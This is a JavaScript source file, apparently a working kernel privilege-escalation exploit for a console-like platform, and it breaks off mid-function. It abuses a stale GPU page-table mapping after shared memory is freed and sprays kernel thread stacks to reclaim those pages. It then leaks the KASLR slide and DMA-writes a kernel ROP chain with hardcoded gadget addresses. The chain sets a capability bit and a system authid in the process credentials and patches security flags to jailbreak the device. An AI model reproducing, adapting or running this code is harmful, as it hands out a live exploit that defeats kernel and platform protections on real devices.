// FILE-SLAB KERNEL RECLAIM (Phase 3). STATIC BATCH.
// R4: the freed GPU-mapped shm pages return to the container-0 buddy free list (object is sub-2MB,
// so no reservation forms). open()->struct file order-0 slab allocs draw container-0 pages too, so
// they CAN land on a freed page. Prior PAT failures were pure HIT RATE (4 pages vs 16GB pool +
// buddy coalescing). R4 fix: "free many GPU-mapped pages and spray many slabs." Here: 64 freed
// pages + 250 file allocs, GPU-read all 64 pages, scan for file.f_ops (0xffffffff8... at +0x8).
// struct file: f_ops@0x8 (kernel .data = KASLR), f_cred@0x10 (ucred* = cap-62 path).

function u32(x) { return x >>> 0; }
function pm4_type3_header(opcode, count) {
  return u32(((1 & 1) << 1) | ((opcode & 0xff) << 8) | (((count - 1) & 0x3fff) << 16) | ((3 & 3) << 30));
}
function dma_data_header() { return u32((2 << 13) | (1 << 15) | (2 << 25) | (1 << 27) | (1 << 31)); }

const MAP_ANON = MAP_ANONYMOUS;
const SHM_ANON = 0x1;
const SYS_SHM_OPEN = 0x1e2, SYS_MLOCK = 0xcb;
const PROT_RW = 0x1 | 0x2, GPU_R = 0x10, GPU_W = 0x20;

const SZ = 0x4000;         // 4 pages — match Phase 2's known-good config
const DMALEN = 0x4000;     // GPU-read all 4 freed pages
const RECLAIM = 128;       // drain warm kstack cache + import fresh onto freed page (threads block safe)
const PIPEFD = 8;          // = pipe rfd (observed stable): park threads select on it directly, wake = write(rfd+1)
const RFD = 0x600400100n;  // store_abs slot for the pipe read fd (DIAG2 page, unused region)
const FIRE = false;        // LIVE cap-62 fire (sanity-gated)
const WAKETEST = false;    // DEAD END: poc_main ROP (native_sequence/native_call) hard-faults (depth-sensitive JSC capture)
const PIPEPARK = true;     // DIAG: run the pipe-select park on the recon path => validate the wake plumbing (no fire)
const TERMTEST = true;     // FIRE with swarm fixes: dropped SF+0x08 driver-magic corruption + re-park (no thr_exit storm) => should survive w/o hard-lock
const SYSTEST = false;     // DONE: poc_main syscalls BROKEN (fresh-capture throws NATIVE_RETURN_ADDRESS; forced-slot crashes). R/W must run at boot-loop depth.
const SFREAD = false;      // read-back done: fire SURVIVED => SF VA mapped R/W (confirmed); exfil zeroed (post-resume frame zeroing). Back to write fire.
const CAP62_ON = true;     // set cap-62 bit in-kernel
const CAP62_VERIFY = false; // sc587/sc636 verify path off (user-confirmed cap-62; focus on clean resume)
const SC587_ON = false;
const SC587_PROBE = false;
const SELFREAD = false;     // push-store self-read retired; clean resume proven by WebProcess survival
const SLIDE = 0x442ac8f0n; // KASLR slide THIS boot (leaked 21:51: S=0xffffffffc50df414, sleepqRA+SP80 agree); re-leak after ANY reboot
const G_STI = 0xffffffff804664f1n;  // sti ; ret   (running = +SLIDE)
const G_SPIN = 0xffffffff8046380an; // jmp self (eb fe) => preemptible spin once IF is restored
// Approach-A cap-62 + lock-teardown gadgets (static VA; running = +SLIDE). From TermFix/finding-cap62-rop.md.
const G0 = 0xffffffff804a59c3n;     // mov rax,r15 ; pop rbx,r12,r14,r15,rbp ; ret  (rax=TD; reloads r15 from [S+0x50])
const GPC = 0xffffffff804993ban;    // pop rcx ; ret
const GADD = 0xffffffff80b67b0dn;   // add rax,rcx ; ret
const GDEREF = 0xffffffff8063310fn; // mov rax,[rax] ; ret
const GOR = 0xffffffff80a19154n;    // or qword [rax],rcx ; ret
const GZ = 0xffffffff80535efcn;     // mov dword [rax],0 ; ret  (rax unchanged)
const GST = 0xffffffff8058ea87n;    // mov qword [rax+0x60],rcx ; ret
const GSAVE = 0xffffffff80a5aa36n;  // mov rsi,rax ; pop rbp ; sub eax,esi ; ret  (stash TD in rsi; eax clobber is discarded)
const GRSI = 0xffffffff80af3ad4n;   // mov rax,rsi ; ret  (restore rax=TD; survives all RMW gadgets)
const GPUSH = 0xffffffff80d664ben;  // push rax ; add rsp,0x18 ; pop rbx,r14,r15,rbp ; ret  (rsp-relative store of rax=caps)
// --- clean-resume pivot gadgets (CleanResume RE; resume into kernel _sleep @0x80e4710c = its own mtx_unlock+IF restore) ---
const G_LEARAX = 0xffffffff80459440n; // lea rax,[rsp+8] ; ret        (rsp-relative base, no baked VA)
const G_PIVOT  = 0xffffffff804586c9n; // lea rsp,[rsi+0x30] ; ret     (down-pivot into scratch C)
const G_RAX2RBP = 0xffffffff804bbaf6n;// push rax ; pop rbp ; ret     (rbp = resume rsp = S+0x78)
const G_RESUME = 0xffffffff80a86882n; // mov rsp,rbp ; pop rbp ; ret -> [S+0x80]=0x80e4710c (kernel clean teardown)
const G_POPRAX = 0xffffffff80498da9n; // pop rax ; ret                (eax=0 normal-wake return value)
const G_RAXRCX = 0xffffffff81ef4d7dn; // push rax ; pop rcx ; ret     (move a GDEREF'd value into rcx for GST exfil)
const WRITEPATH = false;   // read-only WEAPON recon run (recover kstack kernel addr from rbp self-ptr)
const VGPUW = false;       // P GPU_R-only + CPU-write => COW unwires => page frees pool-0 => kstack reclaims
const DUALMAP = false;     // no 2nd mapping
const LATEGPUW = true;     // ESCAPE: add GPU_W via a SEPARATE mprotect AFTER reclaim => attr-only (gvmsw_set_attr),
                           // stale PTE preserved + writable, page stays freed/reclaimed (finding-gpuw-taint-mechanism)
// PROVEN GPU-mappable layout (Phase 1/2): 0x600xxxxxx, 1MB apart (fits SZ=0x10000).
const CMD = 0x600000000n, DST = 0x600010000n, P = 0x600100000n, FILL = 0x600200000n, DIAG = 0x600300000n;
const DIAG2 = 0x600400000n;  // thr_new return code capture
const WBUF = 0x600500000n;   // GPU-mapped source for the DMA-WRITE sentinel
const CMDW = 0x600600000n;   // separate IB/packet buffer for the write submit (avoid clobber)
const VICTIM2 = 0x600700000n; // 2nd mapping of the shm (GPU_W) for the dual-map write primitive
const CMDW2 = 0x600800000n;  // (unused; kept for mmap layout stability)
const GAUTH = 0x600900000n;  // sc587 get_authinfo result buffer (>=136 bytes); buf[1]@+8 = cap bits 60-62
const TSBUF = 0x600a00000n;  // timespec for post-wake nanosleep (let the woken ROP land cap-62)
const WOFF = 0x34b8n;        // page3 +0x4b8: the cpu_switch-return saved-RIP (0x8c45f414) => RIP control on wake
const WSENT = 0xcafebabedeadbeefn;
const PAT = 0x4141414141414141n;

function poc_run() {
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });

  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const ibd = malloc(16); write32(ibd + 0x0, 0xc0023f00); write64(ibd + 0x4, CMD); write32(ibd + 0xc, 7);
  const arg = malloc(16); write32(arg + 0x0, 0); write32(arg + 0x4, 1); write64(arg + 0x8, BigInt(ibd));
  const ibw = malloc(16); write32(ibw + 0x0, 0xc0023f00); write64(ibw + 0x4, CMDW); write32(ibw + 0xc, 7);
  const argw = malloc(16); write32(argw + 0x0, 0); write32(argw + 0x4, 1); write64(argw + 0x8, BigInt(ibw));
  const ibw2 = malloc(16); write32(ibw2 + 0x0, 0xc0023f00); write64(ibw2 + 0x4, CMDW2); write32(ibw2 + 0xc, 7);
  const argw2 = malloc(16); write32(argw2 + 0x0, 0); write32(argw2 + 0x4, 1); write64(argw2 + 0x8, BigInt(ibw2));
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  const c = [];
  // small GPU buffers (CMD only needs the IB; mapped SZ-sized for simplicity, well-separated)
  c.push(sc(SYSCALL.mmap, [CMD, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DST, SZ, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG2, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  // TSBUF timespec: post-wake resume dwell (TERMTEST) AND the post-spray settle (all paths need parked kstacks).
  c.push(sc(SYSCALL.mmap, [TSBUF, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  if (SC587_PROBE) {   // standalone sc636 (no fire): reachable through the sandbox? baseline ret should be 1 (EPERM, cap62 clear)
    c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x800n] }));  // sc636(0,0) ret -> DIAG+0x800 (open clobbers DIAG)
  }
  if (WRITEPATH || FIRE || TERMTEST) {   // GPU-write source (WBUF) + packet buffer (CMDW)
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    if (WRITEPATH) c.push(st(WBUF, WSENT));          // DMA-WRITE source sentinel (sentinel-write path only)
  }
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));

  // stale-PTE setup over 64 pages
  const ftrunc1 = sc(SYSCALL.ftruncate, [0, SZ]);
  const fillmap = sc(SYSCALL.mmap, [FILL, SZ, PROT_RW, MAP_SHARED | MAP_FIXED, 0, 0]);
  const victim  = sc(SYSCALL.mmap, [P, SZ, 0x1 | GPU_R | (VGPUW ? GPU_W : 0), MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const victim2 = sc(SYSCALL.mmap, [VICTIM2, SZ, 0x1 | GPU_R | GPU_W, MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const ftrunc0 = sc(SYSCALL.ftruncate, [0, 0]);
  const closefd = sc(SYSCALL.close, [0]);
  const shmfwd = [{ to: ftrunc1, arg: 0 }, { to: fillmap, arg: 4 }, { to: victim, arg: 4 }];
  if (DUALMAP) shmfwd.push({ to: victim2, arg: 4 });
  shmfwd.push({ to: ftrunc0, arg: 0 }, { to: closefd, arg: 0 });
  c.push(sc(SYS_SHM_OPEN, [SHM_ANON, O_RDWR, 0], { forward: shmfwd }));
  c.push(ftrunc1); c.push(fillmap);
  // Per-page PAT sentinel (16 pages): disambiguates GPU-read-works-but-no-reclaim (PAT) from
  // GPU-not-reading (ZERO) from file-slab reclaim (kernel pointers).
  for (let o = 0n; o < BigInt(SZ); o += 0x1000n) c.push(st(FILL + o, PAT));
  /*KSTACKSENTINEL*/
  c.push(victim);
  c.push(sc(SYS_MLOCK, [P, SZ]));
  c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | (VGPUW ? GPU_W : 0)]));   // COW -> stale GPU PTE on all pages
  if (DUALMAP) {   // 2nd mapping established AFTER P so the page is already pool-0; its PTE is GPU_W
    c.push(victim2);
    c.push(sc(SYS_MLOCK, [VICTIM2, SZ]));
    c.push(sc(SYSCALL.mprotect, [VICTIM2, SZ, PROT_RW | GPU_R | GPU_W]));   // COW -> stale GPU_W PTE (write side)
  }
  c.push(ftrunc0);                                          // free 64 pages -> container-0 buddy list
  // drain refs (insurance; object sub-2MB so likely already buddy): drop fd + FILL shared mapping.
  // do NOT munmap wired victim P: vm_map_unwire_range calls gbase_gvmsw_unmap -> would tear stale PTE.
  c.push(sc(SYSCALL.munmap, [FILL, SZ]));
  c.push(closefd);

  // KSTACK RECLAIM: spray thr_new (0x1c7). Each new thread's kernel stack is allocated by
  // vm_thread_new -> vm_page_grab(container-0 kstack obj, pool 0) == the SAME pool-0 signature that
  // MAP_SHARED anon (QAT) reclaimed. Threads park ALIVE across the GPU read; their kstacks hold saved
  // kernel return addresses (KASLR) + ucred/trapframe pointers. rtp=0 skips all priv checks.
  // Park = BLOCKING select(0,NULL,NULL,NULL,NULL) (0x5d): thread blocks forever in-kernel, NO CPU spin,
  // NO fault, kstack holds the select syscall frame (kernel return addrs). Child ROP chain at park+0x80
  // (shared, read-only). rdi=arg=0 (nfds=0); set rax/rsi/rdx/rcx/r8=0 (NULL sets + NULL timeout).
  // RET-SLED park: tf_rsp lands near stack_base+stack_size with unknown kernel alignment/-8, so fill a
  // wide region with t.ret; wherever RSP lands it slides UP to the select chain at park+0x200.
  // pipe-wake setup is FIRE-ONLY. Recon parks block forever (no wake needed), so it avoids the pipe/dup2
  // and the pipe-select chain entirely => identical to the proven known-good recon park.
  if (FIRE || PIPEPARK || TERMTEST) {
    // old pipe() (0x2a) returns rfd(rax)/wfd(rdx). NO dup2: dup2(rfd,100)=EBADF (sandbox rejects high fds),
    // which corrupts the shared park. Park threads select directly on rfd (= PIPEFD, observed stable at 8);
    // store_abs rfd->RFD so the wake writes wfd(=rfd+1) to wake all parked threads.
    c.push(sc(SYSCALL.pipe, [], { store_abs: [RFD] }));
  }

  const t2 = native_context.targets;
  const park = malloc(0x400);
  for (let a = park + 0x40; a < park + 0x200; a += 8) write64(a, BigInt(t2.ret));  // ret-sled
  let k = park + 0x200;
  const push = (v) => { write64(k, v); k += 8; };
  if (FIRE || PIPEPARK || TERMTEST) {
    // PIPE-WAKE park: select(PIPEFD+1, &readset{PIPEFD}, 0,0, NULL) blocks until PIPEFD readable.
    // The wake write()s the pipe => all parked threads' select() returns. The hijacked one runs its ROP; the
    // others RE-PARK via select(0,NULL..) (block forever) instead of thr_exit. WakeReclaimHazard: mass thr_exit =>
    // 127 kstack-dispose => 127 all-core TLB-shootdown rendezvous; an imperfect-resume IF-off core can't ACK => freeze.
    // Re-parking removes the storm entirely, so even an imperfect resume degrades to one hung thread, not a hard-lock.
    const readset = park + 0x320;
    for (let o = 0; o < 128; o += 8) write64(readset + o, 0n);
    write64(readset + (PIPEFD >> 6) * 8, 1n << BigInt(PIPEFD & 63));   // set the PIPEFD bit
    push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD + 1));                // nfds
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(BigInt(readset));                  // &readset
    push(BigInt(t2.pop_rdx)); push(0n);
    push(BigInt(t2.pop_rcx)); push(0n);
    push(BigInt(t2.pop_r8));  push(0n);                               // NULL timeout
    push(BigInt(t2.syscall_wrapper));
    push(BigInt(t2.pop_rdi)); push(0n);                              // post-wake RE-PARK: select(0,NULL,NULL,NULL,NULL)
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));          // blocks forever => thread stays alive, NEVER exits
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  } else {
    // KNOWN-GOOD recon park: select(0, NULL, NULL, NULL, NULL) blocks in-kernel forever (no callout, no
    // readset, no wake) => kstack holds the select frame for the GPU-read. Proven reclaim path.
    push(BigInt(t2.pop_rdi)); push(0n);                              // nfds=0
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  }
  const tp = malloc(0x68);
  for (let o = 0; o < 0x68; o += 8) write64(tp + o, 0n);
  write64(tp + 0x00, BigInt(t2.ret));              // start_func = ret -> slides the sled to the chain
  write64(tp + 0x10, BigInt(park));                // stack_base
  write64(tp + 0x18, 0x80n);                       // stack_size => RSP ~ park+0x80 (in the sled)
  write64(tp + 0x20, BigInt(park));                // tls_base -> mapped page (avoid %fs=0 fault)
  write64(tp + 0x28, 0x400n);                      // tls_size
  // arg(0x08)=0 => rdi=0=nfds; rtp(0x48)=0 skips priv; child/parent_tid=0 (no writeback)
  for (let i = 0; i < RECLAIM; i++) c.push(sc(SYSCALL.thr_new, [tp, 0x68], i === 0 ? { store_abs: [DIAG2] } : undefined));

  // SETTLE (stability, ALL paths): thr_new RETURNS as soon as the thread is created, but the thread must then be
  // SCHEDULED, run its start_func, and BLOCK in select() before its kstack holds the stable select frame we read/hijack.
  // Without this dwell the GPU read/write races a thread still mid-entry => non-ptr/partial frame => recon MISS or ~1/3
  // fire panic. Sleep lets all 128 park. (Proven need: recon without it hit RECLAIMED_NONPTR / DMA_WRITE_MISS.)
  {
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 15000000n));     // 15ms: past thr_new scheduling + select() entry for 128 threads
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  }

  // ESCAPE: now the page is freed + kstack-reclaimed. Flip GPU_W into the (already CPU-writable,
  // already GPU-wired) entry via a SEPARATE mprotect => routes to gbase_gvmsw_set_attr (attr-only):
  // no re-wire, no gvmsw remap, stale phys preserved => the stale GPU PTE becomes WRITABLE onto the kstack.
  if (LATEGPUW && (WRITEPATH || FIRE || TERMTEST)) c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | GPU_W]));  // attr-only => writable stale PTE

  // Phase 4a: GPU-DMA-WRITE sentinel into the reclaimed kstack (src=WBUF, dst=P+WOFF), then
  // GPU-DMA-READ P->DST to confirm. One gc fd forwarded to both ioctls; CMD reused (batch is ordered).
  const iocw = sc(SYSCALL.ioctl, [0, 0xc0108102, argw]);   // write submit 1 (CMDW) - clean-resume ENTRY pivot
  const iocw2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argw2]); // write submit 2 (CMDW2) - clean-resume C body
  const ioc  = sc(SYSCALL.ioctl, [0, 0xc0108102, arg]);    // read submit (CMD)
  const fwd = TERMTEST ? [{ to: iocw, arg: 0 }, { to: iocw2, arg: 0 }, { to: ioc, arg: 0 }]
            : WRITEPATH ? [{ to: iocw, arg: 0 }, { to: ioc, arg: 0 }] : [{ to: ioc, arg: 0 }];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: fwd }));
  if (TERMTEST) {
    // CLEAN RESUME (CleanResume RE, verified 14.22): cap-62 RMW in scratch C (=S-0x400), then resume into
    // the kernel's own _sleep teardown at [S+0x80]=0x80e4710c (does mtx_unlock_spin + spinlock_exit popfq =>
    // releases the tdq mutex AND restores IF). Our chain touches NO lock/critnest/IF; no spin; process lives.
    // Two DMA writes (skip [S..S+0x28], which hold cpu_switch-RA/rbx/r14/TD/rbp and must stay intact):
    //   (1) ENTRY PIVOT -> [S+0x30..0x60]: rsp-relative down-pivot into C (no baked kstack VA).
    //   (2) C BODY -> [C..C+0xB8]: G0->TD, cap-62 RMW, set rbp=S+0x78 + eax=0, resume at 0x80e4710c.
    // [S+0x50/58/60] clobbered (don't-care); [S+0x68..0x80] FORCED (resume frame); [S+0x88+] untouched.
    const g = (v) => v + SLIDE;
    // Entry pivot [S+0x30..0x60] PLUS a FORCED resume frame [S+0x68..0x80]: the clean resume rets to
    // [S+0x80], which we must not depend on the reclaimed frame for (variance => intermittent panic).
    // All woken threads are select-parked via the same _sleep call site, so the correct target is the
    // invariant 0x80e4710c+slide. [S+0x68/70/78] are not consumed by our resume path (we skip 0x80e473bd's
    // r14/r15 pops; [S+0x78]->rbp is dead), so forcing them to 0 is safe. [S+0x88+] stays untouched.
    const ENTRY = [
      g(G_LEARAX),                             // [S+0x30] rax = rsp+8 = S+0x40
      g(GPC), 0xFFFFFFFFFFFFFB90n, g(GADD),    // [S+0x38,40,48] rcx=-0x470 ; rax = S+0x40-0x470 = C-0x30
      g(GSAVE), 0n,                            // [S+0x50,58] rsi = C-0x30 ; pop rbp(junk<-[S+0x58])
      g(G_PIVOT),                              // [S+0x60] rsp = (C-0x30)+0x30 = C  (enter C body)
      0n, 0n, 0n,                              // [S+0x68,70,78] forced r14/r15/rbp-save (dead on our path)
      g(0xffffffff80e4710cn),                  // [S+0x80] FORCED resume target = full VA (leaked SP80 confirms 0xffffffff80e4710c+slide; 32-bit form wrote a userland RA => SMEP panic)
    ];
    const BODY = SFREAD ? [
      // SFREAD DIAGNOSTIC (read-only): read 3 securityFlags qwords, exfil to kstack scratch C+0x300/0x308/0x310
      // (= post-ROP page-P offsets 0x33b8/0x33c0/0x33c8 in DST; kernel mem => no SMAP). No cap-62/SF write.
      g(G_POPRAX), g(0xffffffff81c94064n), g(GDEREF), g(G_RAXRCX), g(G_LEARAX), g(GPC), 0x270n, g(GADD), g(GST),  // *(C+0x300)=*(SF+0x00)
      g(G_POPRAX), g(0xffffffff81c9406cn), g(GDEREF), g(G_RAXRCX), g(G_LEARAX), g(GPC), 0x230n, g(GADD), g(GST),  // *(C+0x308)=*(SF+0x08) targetId
      g(G_POPRAX), g(0xffffffff81c94088n), g(GDEREF), g(G_RAXRCX), g(G_LEARAX), g(GPC), 0x1F0n, g(GADD), g(GST),  // *(C+0x310)=*(SF+0x24) qaFlags
      g(G_LEARAX), g(GPC), 0x390n, g(GADD), g(G_RAX2RBP), g(G_POPRAX), 0n, g(G_RESUME),                          // resume (G_LEARAX idx 27, delta 0x390)
    ] : [
      g(G0),                                   // [C+0x00] rax=TD (r15 at entry) ; pops junk
      0n, 0n, 0n, 0n, 0n,                      // [C+0x08..0x28] G0 pop targets
      g(GPC), 0x140n, g(GADD), g(GDEREF),      // [C+0x30..0x48] rax=TD+0x140 ; rax=*(..)=ucred
      g(GPC), 0x60n, g(GADD),                  // [C+0x50..0x60] rax=ucred+0x60
      g(GPC), 0x4000000000000000n, g(GOR),     // [C+0x68..0x78] *(ucred+0x60)|=1<<62  => CAP-62 SET ; rax=ucred+0x60
      // AUTHID: *(ucred+0x58)=0x480100000000002c => full SCE system authid (passes cap-62+authid gates: sc573/mdbg cmd0xA)
      g(GPC), 0xFFFFFFFFFFFFFF98n, g(GADD),    // rcx=-0x68 ; rax=ucred+0x60-0x68=ucred-0x08
      g(GPC), 0x480100000000002cn, g(GST),     // *(ucred-0x08+0x60)=*(ucred+0x58)=authid
      // DEBUG SETTINGS (jailbreak proof): the ROP runs in kernel mode, so GOR/GST patch securityFlags
      // (14.22 VA 0xffffffff81c94064, DebugSettings agent: 138-ref port-verified) DIRECTLY - no post-elevation
      // syscall needed (sc573 is nosys on 14.00; mdbg exposes no kernel-range write). Same single batch.
      g(G_POPRAX), g(0xffffffff81c94064n), g(GPC), 0x04n, g(GOR),                 // *(SF+0x00)|=0x04  QA-flags-VALID master gate
      g(G_POPRAX), g(0xffffffff81c94028n), g(GPC), 0xFFFFFFFFFFFFFFFFn, g(GST),   // *(SF+0x24)=FF.. qaFlags[0..7]  (GST=mov[rax+0x60]; rax=SF+0x24-0x60)
      g(G_POPRAX), g(0xffffffff81c94030n), g(GPC), 0xFFFFFFFFFFFFFFFFn, g(GST),   // *(SF+0x2C)=FF.. qaFlags[8..15] (superset => debug_menu bit guaranteed)
      // DROPPED (WriteTargetSafety): *(SF+0x08)|=0x8200 corrupted the {0x8102,0xA142} driver magic (GPU/DCE/NVMe/thermal
      // check via acpi_cmp_pad_hdr_check_hid_pair) => delayed driver wedge = the hard-lock. SF+0x09 is NOT targetId.
      // Also dropped SF+0x88 utokenFlags (unneeded). Keep only gate+qaFlags (confirmed flag-only, safe).
      g(G_LEARAX),                             // rax = rsp+8 (= C + (idx+2)*8)
      g(GPC), 0x340n, g(GADD),                 // rax = ...+0x340 = S+0x78 (delta re-derived: 0x478-(37+2)*8; G_LEARAX back to idx 37 after -10 cells)
      g(G_RAX2RBP),                            // [C+0xA0] rbp = S+0x78 (resume rsp target)
      g(G_POPRAX), 0n,                         // [C+0xA8,0xB0] rax=0 (eax=0 normal-wake return)
      g(G_RESUME),                             // [C+0xB8] mov rsp,rbp;pop rbp;ret -> [S+0x80]=0x80e4710c
    ];
    for (let i = 0; i < ENTRY.length; i++) c.push(st(WBUF + BigInt(i * 8), ENTRY[i]));
    for (let i = 0; i < BODY.length; i++) c.push(st(WBUF + 0x100n + BigInt(i * 8), BODY[i]));
    // write 1: entry pivot -> [S+0x30]
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, P + WOFF + 0x30n));
    c.push(st(CMDW + 0x18n, BigInt(ENTRY.length * 8)));
    // write 2: C body -> [C] = [S-0x400]
    c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));
    c.push(st(CMDW2 + 0x10n, P + WOFF - 0x400n));
    c.push(st(CMDW2 + 0x18n, BigInt(BODY.length * 8)));
  } else if (WRITEPATH) {
    // WRITE packet in CMDW: src=WBUF, dst=P+WOFF, size=8 (separate buffer => no clobber by read packet)
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, (DUALMAP ? VICTIM2 : P) + WOFF));   // write via GPU_W stale PTE (victim2)
    c.push(st(CMDW + 0x18n, 8n));
  }
  // READ packet in CMD: src=P, dst=DST, size=DMALEN
  c.push(st(CMD + 0x00n, (dmah << 32n) | header));
  c.push(st(CMD + 0x08n, P));
  c.push(st(CMD + 0x10n, DST));
  c.push(st(CMD + 0x18n, BigInt(DMALEN)));
  if (WRITEPATH || TERMTEST) c.push(iocw);   // write submit 1 (entry pivot / sentinel)
  if (TERMTEST) c.push(iocw2);               // write submit 2 (clean-resume C body)
  if (!SFREAD) c.push(ioc);                  // normal: read the planted kstack into DST (confirm chain landed)
  if (FIRE || TERMTEST) {
    // WAKE: write 1 byte to wfd => all parked threads' select() returns => the reclaimed thread resumes
    // through [S], runs the planted chain, sets cap-62, and CLEAN-RESUMES into 0x80e4710c (process lives).
    const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
    c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));
  }
  if (TERMTEST) {
    // Dwell so the woken thread finishes its chain + clean resume before the batch returns to JS.
    c.push(st(TSBUF + 0x00n, 0n));              // tv_sec = 0
    c.push(st(TSBUF + 0x08n, 20000000n));       // tv_nsec = 20ms
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  }
  if (SFREAD) c.push(ioc);                   // SFREAD: read AFTER wake+dwell => captures the ROP's exfil at C+0x300..
  return c;
}

// LIVE cap-62: build the ROP chain (finding-cap62-rop.md) from the per-boot leak and GPU-write it onto
// the reclaimed kstack, then nanosleep past the select() wake so the corrupted thread fires it IN-PROCESS
// and clean-returns (leave;ret) => process survives with cap-62 set. q(off) = hex string of DST[off].
// Compile an ENTIRE poc_run-style plan (st()/sc() descriptors, with forward/store_abs) into ONE ROP
// chain and fire it with a SINGLE trigger. Memory cost ~= one native_call regardless of plan length
// (native_call OOMs by COUNT: 2 font triggers + 2 arm_stage per call, leaks after ~3). Proven survivable
// by the boot pass, which runs poc_run's whole plan this way and resumes cleanly (pivots to ROP_H, no
// *(c1) restore). Swaps build_call_chain(1) -> build_call_sequence(N).
function native_sequence(calls) {
  if (!native_context || !arw_handoff || !stage_view) throw new Error('native context not ready');
  if (!Array.isArray(calls) || calls.length < 1) throw new Error('empty sequence');
  const { stage, targets } = native_context;
  const snapshot = snapshot_carrier();
  for (let i = 0; i < calls.length; i++) seed_result(RESULT_OFF + i * 8);
  // Reuse the pivot's SAVED c1 (boot.js:375 -> stage 0x3F00/0x3F08). A fresh capture is depth-sensitive
  // and faults from poc_main's JS depth (saved=0x74). The syscalls clobber [c1], so pass the saved return
  // (0x3F08) as restore => build_call_sequence rewrites [c1] before pop_rsp c1 => clean resume (this is
  // exactly what native_call/native_syscall do with forced_slot + forced_restore).
  const lo = stage_view.getUint32(0x3F00, true), hi = stage_view.getUint32(0x3F04, true);
  if (!hi || hi >= 0x80000000 || (lo & 7)) throw new Error('SEQ_SAVED_C1|' + hi.toString(16) + ',' + lo.toString(16));
  const c1 = hi * 4294967296 + lo;
  const c1ret = (BigInt(stage_view.getUint32(0x3F0C, true)) << 32n) | BigInt(stage_view.getUint32(0x3F08, true));
  try {
    arm_stage();
    build_call_sequence(stage, targets, calls, c1, RESULT_OFF, { slot: c1, value: c1ret });
    trigger_stage();
  } finally {
    disarm_stage();
    restore_carrier(snapshot);
    try { arw_handoff.properties_context.setLineDash(DASH); } catch (ignore) {}
  }
  if (!carrier_matches(snapshot)) throw new Error('SEQ_CARRIER_RESTORE');
  const out = [];
  for (let i = 0; i < calls.length; i++) {
    const rl = stage_view.getUint32(RESULT_OFF + i * 8, true);
    const rh = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
    out.push((BigInt(rh) << 32n) | BigInt(rl));
  }
  return out;
}

function fire_cap62(q) {
  const T = native_context.targets;
  const b = (o) => BigInt('0x' + q(o));
  // SANITY GATE (never fire on a garbage/non-select frame -> would panic): S must be a kernel .text RA
  // and the slide from S (mi_switch post-call) must equal the slide from sleepqRA (sleepq post-call).
  const sVal = b(0x34b8), sqVal = b(0x34e8);
  const slide = sVal - 0x80e32b24n;
  if ((sVal >> 32n) !== 0xffffffffn || (sqVal - 0x80e472c7n) !== slide) {
    beacon('FIRE', 'ABORT bad frame: S=' + sVal.toString(16) + ' sleepqRA=' + sqVal.toString(16) + ' (slide mismatch) => NOT firing'); flush_beacons();
    return;
  }
  const g = (s) => s + slide;
